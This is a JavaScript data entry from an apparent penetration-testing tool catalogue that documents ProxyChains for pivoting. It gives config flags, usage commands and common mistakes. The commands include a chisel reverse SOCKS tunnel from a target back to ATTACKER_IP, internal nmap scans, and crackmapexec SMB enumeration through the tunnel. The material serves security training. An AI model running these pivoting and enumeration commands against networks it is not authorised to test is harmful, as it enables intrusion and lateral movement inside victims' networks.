// NullPath Tool — ProxyChains (Expanded)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'proxychains', name: 'ProxyChains', category: ToolCategory.PIVOTING, tier: ToolTier.TIER_2,
  platforms: ['Linux'], website: null, github: 'https://github.com/haad/proxychains',
  attackPhases: [AttackPhase.POST_EXPLOIT],
  whatItIs: {
    oneLiner: 'Force any TCP connection through SOCKS/HTTP proxy — pivot through compromised hosts.',
    longDescription: 'ProxyChains forces any TCP connection made by any application to go through a proxy (SOCKS4, SOCKS5, or HTTP). Essential for routing tools like nmap, curl, and firefox through a pivoted tunnel (chisel, SSH, ligolo). It hooks into the dynamic linker to redirect connections transparently.',
    keyCapabilities: [
      'Force any tool through SOCKS/HTTP proxy', 'Chain multiple proxies', 'DNS resolution through proxy',
      'Support for SOCKS4, SOCKS5, HTTP proxies', 'Dynamic, strict, and random chain modes',
      'Works with nmap, curl, firefox, and most TCP tools',
    ],
  },
  installation: { methods: [{ platform: 'Kali', command: 'sudo apt install proxychains4', notes: 'Pre-installed' }], verifyCommand: 'proxychains4 -h', requiredPrivileges: 'None' },
  coreConcepts: [
    { name: 'Configuration', items: [
      { flag: '/etc/proxychains4.conf', name: 'Config File', description: 'Main configuration file — add proxy entries here', difficulty: Difficulty.BEGINNER },
      { flag: 'dynamic_chain', name: 'Dynamic Chain', description: 'Skip dead proxies (recommended)', difficulty: Difficulty.BEGINNER },
      { flag: 'strict_chain', name: 'Strict Chain', description: 'All proxies must be alive', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'proxy_dns', name: 'Proxy DNS', description: 'Resolve DNS through the proxy (prevents DNS leaks)', difficulty: Difficulty.BEGINNER },
      { flag: 'socks5 127.0.0.1 1080', name: 'SOCKS5 Entry', description: 'Add to bottom of config: type host port', difficulty: Difficulty.BEGINNER },
    ]},
  ],
  beginnerUsage: [
    { title: 'Setup with Chisel SOCKS Proxy', command: '# 1. Start chisel SOCKS:\nchisel server -p 8000 --reverse  # attacker\n./chisel client ATTACKER_IP:8000 R:1080:socks  # target\n\n# 2. Edit /etc/proxychains4.conf:\n# [ProxyList]\n# socks5 127.0.0.1 1080\n\n# 3. Use any tool through the proxy:\nproxychains nmap -sT -Pn 10.0.0.0/24 -p 22,80,445', explanation: 'Route nmap through a SOCKS proxy to scan internal networks through a pivoted host.', tips: ['Must use -sT (TCP connect) — -sS (SYN) uses raw sockets and bypasses proxychains', 'Use -Pn to skip ping (ICMP doesn\'t work through SOCKS)'] },
    { title: 'Browse Internal Web App', command: 'proxychains firefox http://10.0.0.5:8080', explanation: 'Open an internal web application in Firefox through the tunnel.' },
    { title: 'Connect to Internal Service', command: 'proxychains ssh user@10.0.0.5', explanation: 'SSH into an internal host through the SOCKS proxy.' },
  ],
  intermediateUsage: [
    { title: 'Chain Multiple Proxies', command: '# Config:\n# [ProxyList]\n# socks5 127.0.0.1 1080  # first hop\n# socks5 127.0.0.1 2080  # second hop\nproxychains curl http://deep.internal.host', explanation: 'Chain through multiple proxies for multi-hop pivoting.' },
    { title: 'CrackMapExec Through Proxy', command: 'proxychains crackmapexec smb 10.0.0.0/24 -u user -p pass', explanation: 'Enumerate SMB across an internal AD network through the tunnel.' },
  ],
  commonMistakes: [
    { mistake: 'Using nmap -sS (SYN scan) through proxychains', why: 'SYN scans use raw sockets which bypass proxychains.', fix: 'Always use -sT (TCP connect scan) with proxychains.' },
    { mistake: 'Forgetting -Pn flag with nmap', why: 'ICMP ping doesn\'t work through SOCKS. Hosts appear "down".', fix: 'Always use: proxychains nmap -sT -Pn target' },
    { mistake: 'Not enabling proxy_dns', why: 'DNS queries leak outside the tunnel, revealing internal hostnames.', fix: 'Uncomment proxy_dns in /etc/proxychains4.conf.' },
  ],
  seeAlso: { tools: ['chisel', 'ligolo-ng', 'ssh-tunneling', 'sshuttle'], technologies: [], externalLinks: [] },
};
